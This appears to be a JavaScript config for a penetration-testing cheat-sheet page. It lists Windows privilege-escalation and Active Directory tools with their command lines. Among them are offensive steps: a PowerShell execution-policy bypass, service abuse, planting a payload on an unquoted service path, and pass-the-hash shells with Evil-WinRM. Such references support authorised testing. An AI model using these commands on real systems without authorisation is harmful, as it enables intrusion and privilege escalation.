const toolsWindowsConfig = {
  "background": "../assets/images/atlantis.png",
  "tools":
  [
    {
      "id": "winpeas",
      "name": "winPEAS",
      "desc": "Automated Windows privesc checks",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[Fast scan] — winPEAS.exe cmd fast",
        "[Full scan] — winPEAS.exe",
        {
          "c": "---- Output -----"
        },
        "[Log to file] — winPEAS.exe cmd log:log.txt",
        "[No colors (parsing)] — winPEAS.exe cmd notcolor"
      ]
    },
    {
      "id": "seatbelt",
      "name": "Seatbelt",
      "desc": "Windows security and config enumeration",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[System checks] — Seatbelt.exe -group=system",
        "[User checks] — Seatbelt.exe -group=user",
        "[All checks] — Seatbelt.exe -group=all",
        {
          "c": "---- Output -----"
        },
        "[Output to file] — Seatbelt.exe -group=all --outputfile=C:\\temp\\out.txt"
      ]
    },
    {
      "id": "sharpup",
      "name": "SharpUp",
      "desc": "Check for privesc opportunities",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[Run all checks] — SharpUp.exe",
        "[Specific check] — SharpUp.exe audit ModifiableServiceBinaries"
      ]
    },
    {
      "id": "powerup",
      "name": "PowerUp",
      "desc": "PowerShell privesc checks and exploitation",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[Load & run all checks] — powershell -ep bypass -c \"Import-Module .\\PowerUp.ps1; Invoke-AllChecks\"",
        {
          "c": "---- Exploitation -----"
        },
        "[Abuse modifiable service] — Invoke-ServiceAbuse -Name '<SERVICE>' -UserName 'user'",
        "[Unquoted service path] — Write-ServiceBinary -Name '<SERVICE>' -Path 'C:\\path\\payload.exe'"
      ]
    },
    {
      "id": "bloodhound",
      "name": "BloodHound",
      "desc": "Visualize AD attack paths",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[Collect data] — SharpHound.exe -c All",
        "[Import into BloodHound] — Launch BloodHound GUI, drag-and-drop the zip",
        {
          "c": "---- Queries -----"
        },
        "[Shortest path to DA] — Analysis > Shortest Paths to Domain Admins",
        "[Kerberoastable accounts] — Analysis > List all Kerberoastable Accounts"
      ]
    },
    {
      "id": "evilwinrm",
      "name": "Evil-WinRM",
      "desc": "Interactive WinRM shell for Windows",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[Connect] — evil-winrm -i <IP> -u user -p password",
        "[Pass the hash] — evil-winrm -i <IP> -u user -H <HASH>",
        {
          "c": "---- Options -----"
        },
        "[Load PowerShell scripts] — evil-winrm -i <IP> -u user -p password -s /path/scripts/",
        "[Load executables] — evil-winrm -i <IP> -u user -p password -e /path/exes/"
      ]
    }
  ]
};
